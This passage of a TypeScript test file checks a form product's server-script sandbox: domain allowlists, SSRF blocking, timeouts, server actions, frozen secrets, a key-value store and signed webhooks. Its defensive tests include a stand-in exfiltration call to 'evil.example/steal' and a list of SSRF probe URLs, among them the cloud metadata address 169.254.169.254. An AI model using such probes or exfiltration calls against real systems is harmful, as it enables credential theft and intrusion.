      frozen: true,
      status: 201,
      ok: true,
      remoteId: 'rmt-42',
    });
    expect(calls).toEqual([
      {
        url: 'https://hooks.acme.example/events',
        method: 'POST',
        auth: 'Bearer secret-token-123',
      },
    ]);
    expect(res.outboundRequests).toHaveLength(1);
    expect(res.outboundRequests?.[0]).toMatchObject({
      method: 'POST',
      url: 'https://hooks.acme.example/events',
      status: 201,
      ok: true,
    });
  });

  it('runServerScriptAsync blocks non-allowlisted domains, private/loopback IPs, and enforces async timeout', async () => {
    const mockFetch: typeof fetch = async () =>
      new Response('{"ok":true}', { status: 200 });

    // Non-allowlisted domain
    const blockedDomain = await runServerScriptAsync(
      `async function onSubmit({ ctx }) { return await ctx.fetch('https://evil.example/steal'); }`,
      {
        values: {},
        formMeta: SHOWCASE_META,
        scriptConfig: { allowedDomains: ['api.good.example'], secrets: {} },
      },
      { fetchImpl: mockFetch }
    );
    expect(blockedDomain.ok).toBe(false);
    expect(blockedDomain.error).toMatch(/not in allowedDomains/i);
    expect(blockedDomain.outboundRequests).toHaveLength(1);
    expect(blockedDomain.outboundRequests?.[0]?.ok).toBe(false);

    // Private/loopback/metadata IPs blocked even with wildcard, unless explicitly listed
    const privateUrls = [
      'http://127.0.0.1:8080/admin',
      'http://10.0.0.5/internal',
      'http://169.254.169.254/latest/meta-data/',
      'http://192.168.1.10/router',
      'http://[::1]:3000/secret',
      'http://localhost:3000/api',
    ];
    for (const url of privateUrls) {
      const blockedIp = await runServerScriptAsync(
        `async function onSubmit({ ctx }) { return await ctx.fetch('${url}'); }`,
        {
          values: {},
          formMeta: SHOWCASE_META,
          scriptConfig: { allowedDomains: ['*.local', 'api.example.com'], secrets: {} },
        },
        { fetchImpl: mockFetch }
      );
      expect(blockedIp.ok, `expected ${url} to be blocked`).toBe(false);
      expect(blockedIp.error).toMatch(/private or loopback/i);
    }

    // Even when localhost is in allowedDomains, it is blocked unless PERGUNTA_ALLOW_PRIVATE_FETCH=true
    const prevAllowPrivate = process.env.PERGUNTA_ALLOW_PRIVATE_FETCH;
    delete process.env.PERGUNTA_ALLOW_PRIVATE_FETCH;
    try {
      const blockedLocalhost = await runServerScriptAsync(
        `async function onSubmit({ ctx }) {
          const res = await ctx.fetch('http://localhost:3000/ping');
          return await res.json();
        }`,
        {
          values: {},
          formMeta: SHOWCASE_META,
          scriptConfig: { allowedDomains: ['localhost'], secrets: {} },
        },
        { fetchImpl: mockFetch }
      );
      expect(blockedLocalhost.ok).toBe(false);
      expect(blockedLocalhost.error).toMatch(/private or loopback/i);

      process.env.PERGUNTA_ALLOW_PRIVATE_FETCH = 'true';
      const explicitLocalhost = await runServerScriptAsync(
        `async function onSubmit({ ctx }) {
          const res = await ctx.fetch('http://localhost:3000/ping');
          return await res.json();
        }`,
        {
          values: {},
          formMeta: SHOWCASE_META,
          scriptConfig: { allowedDomains: ['localhost'], secrets: {} },
        },
        { fetchImpl: mockFetch }
      );
      expect(explicitLocalhost.ok).toBe(true);
      expect(explicitLocalhost.output).toEqual({ ok: true });
    } finally {
      if (prevAllowPrivate === undefined) {
        delete process.env.PERGUNTA_ALLOW_PRIVATE_FETCH;
      } else {
        process.env.PERGUNTA_ALLOW_PRIVATE_FETCH = prevAllowPrivate;
      }
    }

    // Async hanging promise times out cleanly
    const timedOut = await runServerScriptAsync(
      `async function onSubmit() { return await new Promise(() => {}); }`,
      { values: {}, formMeta: SHOWCASE_META },
      { timeoutMs: 50 }
    );
    expect(timedOut.ok).toBe(false);
    expect(timedOut.error).toMatch(/timed out/i);
  });

  it('runServerActionAsync executes named actions with ctx.fetch, frozen ctx.secrets, fallback action_<name>, and sandbox enforcement', async () => {
    const mockFetch: typeof fetch = async (input, init) => {
      const url = typeof input === 'string' ? input : input.toString();
      const headers = (init?.headers ?? {}) as Record<string, string>;
      if (url.includes('api.zippopotam.us/us/90210')) {
        return new Response(
          JSON.stringify({
            country: 'United States',
            'post code': '90210',
            places: [{ 'place name': 'Beverly Hills', state: 'California' }],
            authEcho: headers.Authorization || null,
          }),
          { status: 200, headers: { 'Content-Type': 'application/json' } }
        );
      }
      return new Response('Not Found', { status: 404 });
    };

    const script = `
      const actions = {
        async lookupPostalCode({ postalCode, country }, ctx) {
          let secretsFrozen = false;
          try {
            ctx.secrets.API_KEY = 'mutated';
          } catch {
            secretsFrozen = true;
          }
          const res = await ctx.fetch(
            'https://api.zippopotam.us/' + country + '/' + postalCode,
            { headers: { Authorization: 'Bearer ' + ctx.secrets.API_KEY } }
          );
          const json = await res.json();
          console.log('lookup ok for', ctx.formMeta.slug);
          return {
            city: json.places[0]['place name'],
            state: json.places[0].state,
            secretsFrozen,
            authEcho: json.authEcho,
            fromValues: ctx.values.country,
          };
        },
        listItems() {
          return ['alpha', 'beta'];
        },
      };

      async function action_ping(params) {
        return 'pong:' + (params.msg || '');
      }
    `;

    // 1. Primary actions[name] with ctx.fetch + ctx.secrets
    const lookupRes = await runServerActionAsync(
      script,
      {
        action: 'lookupPostalCode',
        params: { postalCode: '90210', country: 'us' },
        values: { country: 'us' },
        formMeta: SHOWCASE_META,
        scriptConfig: {
          allowedDomains: ['api.zippopotam.us'],
          secrets: { API_KEY: 'zip-secret' },
        },
      },
      { fetchImpl: mockFetch }
    );
    expect(lookupRes.ok).toBe(true);
    expect(lookupRes.action).toBe('lookupPostalCode');
    expect(lookupRes.data).toEqual({
      city: 'Beverly Hills',
      state: 'California',
      secretsFrozen: true,
      authEcho: 'Bearer zip-secret',
      fromValues: 'us',
    });
    expect(lookupRes.outboundRequests).toHaveLength(1);
    expect(lookupRes.outboundRequests[0]).toMatchObject({
      method: 'GET',
      url: 'https://api.zippopotam.us/us/90210',
      status: 200,
      ok: true,
    });
    expect(lookupRes.logs[0]).toMatchObject({
      level: 'log',
      hook: 'action:lookupPostalCode',
    });

    // 2. Array and primitive return values preserved cleanly as `data`
    const arrRes = await runServerActionAsync(script, {
      action: 'listItems',
      formMeta: SHOWCASE_META,
    });
    expect(arrRes.ok).toBe(true);
    expect(arrRes.data).toEqual(['alpha', 'beta']);

    const fallbackRes = await runServerActionAsync(script, {
      action: 'ping',
      params: { msg: 'hi' },
      formMeta: SHOWCASE_META,
    });
    expect(fallbackRes.ok).toBe(true);
    expect(fallbackRes.data).toBe('pong:hi');

    // 3. Missing action returns clear error
    const missingRes = await runServerActionAsync(script, {
      action: 'doesNotExist',
      formMeta: SHOWCASE_META,
    });
    expect(missingRes.ok).toBe(false);
    expect(missingRes.data).toBeNull();
    expect(missingRes.error).toBe(
      'Server action "doesNotExist" is not defined in onSubmit.js'
    );

    // 4. Blocked domain enforcement
    const blockedDomain = await runServerActionAsync(
      script,
      {
        action: 'lookupPostalCode',
        params: { postalCode: '90210', country: 'us' },
        formMeta: SHOWCASE_META,
        scriptConfig: { allowedDomains: ['other.example.com'], secrets: {} },
      },
      { fetchImpl: mockFetch }
    );
    expect(blockedDomain.ok).toBe(false);
    expect(blockedDomain.error).toMatch(/not in allowedDomains/i);
    expect(blockedDomain.outboundRequests).toHaveLength(1);
    expect(blockedDomain.outboundRequests[0]?.ok).toBe(false);

    // 5. Private/loopback IP SSRF block
    const blockedIp = await runServerActionAsync(
      `const actions = { async probe(_p, ctx) { return await ctx.fetch('http://127.0.0.1:8080/internal'); } };`,
      {
        action: 'probe',
        formMeta: SHOWCASE_META,
        scriptConfig: { allowedDomains: ['api.zippopotam.us'], secrets: {} },
      },
      { fetchImpl: mockFetch }
    );
    expect(blockedIp.ok).toBe(false);
    expect(blockedIp.error).toMatch(/private or loopback/i);
  });

  it('supports ctx.kv read/set/incr/delete/list with await ergonomics and dryRun isolation', async () => {
    const form = await createForm({
      title: 'KV Engine Isolation Form',
      description: '',
      blocks: [],
      clientScript: '',
      serverScript: '',
    });

    try {
      await kvSet(form.id, 'seats_left', 10);

      const script = `
        async function onSubmit({ ctx }) {
          const before = await ctx.kv.get('seats_left');
          const after = await ctx.kv.incr('seats_left', -3);
          await ctx.kv.set('last_buyer', 'Ada');
          const all = await ctx.kv.list();
          const removed = await ctx.kv.delete('last_buyer');
          return { before, after, count: all.length, removed };
        }
      `;

      // 1. dryRun: true reads from DB (10) but never mutates DB
      const dryRes = await runServerScriptAsync(
        script,
        { values: {}, formMeta: { ...SHOWCASE_META, id: form.id } },
        { kvStore: createKvAdapter(form.id, { dryRun: true }) }
      );
      expect(dryRes.ok).toBe(true);
      expect(dryRes.output).toEqual({
        before: 10,
        after: 7,
        count: 2,
        removed: true,
      });
      expect(dryRes.kvChanges?.map((c) => `${c.op}:${c.key}`)).toEqual([
        'incr:seats_left',
        'set:last_buyer',
        'delete:last_buyer',
      ]);
      // Real DB value is STILL 10!
      expect(await kvGet(form.id, 'seats_left')).toBe(10);

      // 2. dryRun: false persists changes directly to DB
      const liveRes = await runServerScriptAsync(
        script,
        { values: {}, formMeta: { ...SHOWCASE_META, id: form.id } },
        { kvStore: createKvAdapter(form.id, { dryRun: false }) }
      );
      expect(liveRes.ok).toBe(true);
      expect(await kvGet(form.id, 'seats_left')).toBe(7);
      expect(await kvGet(form.id, 'last_buyer')).toBeUndefined();
    } finally {
      await deleteForm(form.id);
    }
  });

  it('supports ctx.webhook with HMAC-SHA256 signature verification, 5xx retries, and allowlist/SSRF blocking', async () => {
    let callCount = 0;
    let lastHeaders: Record<string, string> = {};
    let lastBody = '';

    const flakyFetch: typeof fetch = async (_url, init) => {
      callCount += 1;
      lastHeaders = (init?.headers ?? {}) as Record<string, string>;
      lastBody = String(init?.body ?? '');
      if (callCount < 3) {
        return new Response('Upstream error', { status: 502 });
      }
      return new Response('{"accepted":true}', { status: 200 });
    };

    const secret = 'whsec_test_12345';
    const script = `
      async function onSubmit({ values, ctx }) {
        const res = await ctx.webhook(
          'https://hooks.partner.example/ingest',
          { email: values.email, ok: true },
          { secret: ctx.secrets.WEBHOOK_SECRET, maxRetries: 2 }
        );
        return {
          delivered: res.ok,
          status: res.status,
          attempts: res.attempts,
          signature: res.signature,
        };
      }
    `;

    const res = await runServerScriptAsync(
      script,
      {
        values: { email: 'ada@example.com' },
        formMeta: SHOWCASE_META,
        scriptConfig: {
          allowedDomains: ['hooks.partner.example'],
          secrets: { WEBHOOK_SECRET: secret },
        },
      },
      { fetchImpl: flakyFetch, timeoutMs: 4000 }
    );

    expect(res.ok).toBe(true);
    expect(callCount).toBe(3);
    expect(res.output?.delivered).toBe(true);
    expect(res.output?.status).toBe(200);
    expect(res.output?.attempts).toBe(3);

    const expectedSig = `sha256=${crypto
      .createHmac('sha256', secret)
      .update(lastBody)
      .digest('hex')}`;
    expect(lastHeaders['X-Pergunta-Signature']).toBe(expectedSig);
    expect(lastHeaders['X-Pergunta-Event']).toBe('form.submitted');
    expect(lastHeaders['X-Pergunta-Timestamp']).toMatch(/^\d+$/);
    expect(computeWebhookSignature(lastBody, secret)).toBe(expectedSig);
    expect(res.webhookDeliveries).toHaveLength(1);
    expect(res.webhookDeliveries?.[0]).toMatchObject({
      ok: true,
      statusCode: 200,
      attempts: 3,
      signature: expectedSig,
    });

    // Allowlist & SSRF block on ctx.webhook
    const blocked = await runServerScriptAsync(
      `async function onSubmit({ ctx }) {
        return await ctx.webhook('http://127.0.0.1:9000/hook', { a: 1 });
      }`,
      {
        values: {},
        formMeta: SHOWCASE_META,
        scriptConfig: { allowedDomains: ['hooks.partner.example'], secrets: {} },
      },
      { fetchImpl: flakyFetch }
    );
    expect(blocked.ok).toBe(false);
    expect(blocked.error).toMatch(/private or loopback/i);
    expect(blocked.webhookDeliveries).toHaveLength(1);
    expect(blocked.webhookDeliveries?.[0]?.ok).toBe(false);
  });

  it('runBeforeLoadAsync bypasses with 0 overhead when undefined and hydrates initialValues/overrides when defined', async () => {
    const bypass = await runBeforeLoadAsync(
      `function onSubmit() { return { ok: true }; }`,
      { formMeta: SHOWCASE_META }
    );
    expect(bypass).toEqual({
      ok: true,
      logs: [],
      outboundRequests: [],
      durationMs: 0,
    });

    const kv = createInMemoryKvAdapter({ seats_left: 5 });
    const hydrated = await runBeforeLoadAsync(
      `async function onBeforeLoad({ formMeta, urlParams, ctx }) {
        const left = await ctx.kv.get('seats_left');
        console.log('hydrating', formMeta.slug, left);
        return {
          initialValues: { seatsLeft: left, coupon: urlParams.promo || '' },
          optionsOverrides: { tier: ['standard', 'vip'] },
          fieldOverrides: { seats: { hint: left + ' left' } },
          meta: { cohort: '2026', secretOk: ctx.secrets.MODE === 'prod' },
        };
      }`,
      {
        formMeta: SHOWCASE_META,
        urlParams: { promo: 'EARLY' },
        scriptConfig: { allowedDomains: [], secrets: { MODE: 'prod' } },
      },
      { kvStore: kv }
    );

    expect(hydrated.ok).toBe(true);
    expect(hydrated.initialValues).toEqual({ seatsLeft: 5, coupon: 'EARLY' });
    expect(hydrated.optionsOverrides).toEqual({ tier: ['standard', 'vip'] });
    expect(hydrated.fieldOverrides).toEqual({ seats: { hint: '5 left' } });
    expect(hydrated.meta).toEqual({ cohort: '2026', secretOk: true });
    expect(hydrated.logs).toHaveLength(1);
    expect(hydrated.logs[0]?.hook).toBe('onBeforeLoad');
  });

  it('passes frozen ctx.user into onBeforeLoad, actions, and onSubmit (or null when anonymous)', async () => {
    const authUser = {
      sub: 'auth0|ada123',
      name: 'Ada Lovelace',
      email: 'ada@pergunta.dev',
      picture: 'https://example.com/ada.png',
    };

    const script = `
      function onBeforeLoad({ ctx }) {
        return { initialValues: { who: ctx.user ? ctx.user.email : 'anon' } };
      }
      const actions = {
        whoami(_p, ctx) {
          return { sub: ctx.user ? ctx.user.sub : null };
        }
      };
      function onSubmit({ ctx }) {
        return {
          userEmail: ctx.user ? ctx.user.email : null,
          frozen: ctx.user ? Object.isFrozen(ctx.user) : false,
        };
      }
    `;

    const beforeAuthed = await runBeforeLoadAsync(script, {
      formMeta: SHOWCASE_META,
      user: authUser,
    });
    expect(beforeAuthed.ok).toBe(true);
    expect(beforeAuthed.initialValues).toEqual({ who: 'ada@pergunta.dev' });

    const beforeAnon = await runBeforeLoadAsync(script, {
      formMeta: SHOWCASE_META,
      user: null,
    });
    expect(beforeAnon.initialValues).toEqual({ who: 'anon' });

    const actionAuthed = await runServerActionAsync(script, {
      action: 'whoami',
      formMeta: SHOWCASE_META,
      user: authUser,
    });
    expect(actionAuthed.ok).toBe(true);
    expect(actionAuthed.data).toEqual({ sub: 'auth0|ada123' });

    const submitAuthed = await runServerScriptAsync(script, {
      values: {},
      formMeta: SHOWCASE_META,
      user: authUser,
    });
    expect(submitAuthed.ok).toBe(true);
    expect(submitAuthed.output).toEqual({
      userEmail: 'ada@pergunta.dev',
      frozen: true,
    });

    const submitAnon = await runServerScriptAsync(script, {
      values: {},
      formMeta: SHOWCASE_META,
    });
    expect(submitAnon.ok).toBe(true);
    expect(submitAnon.output).toEqual({ userEmail: null, frozen: false });
  });
});
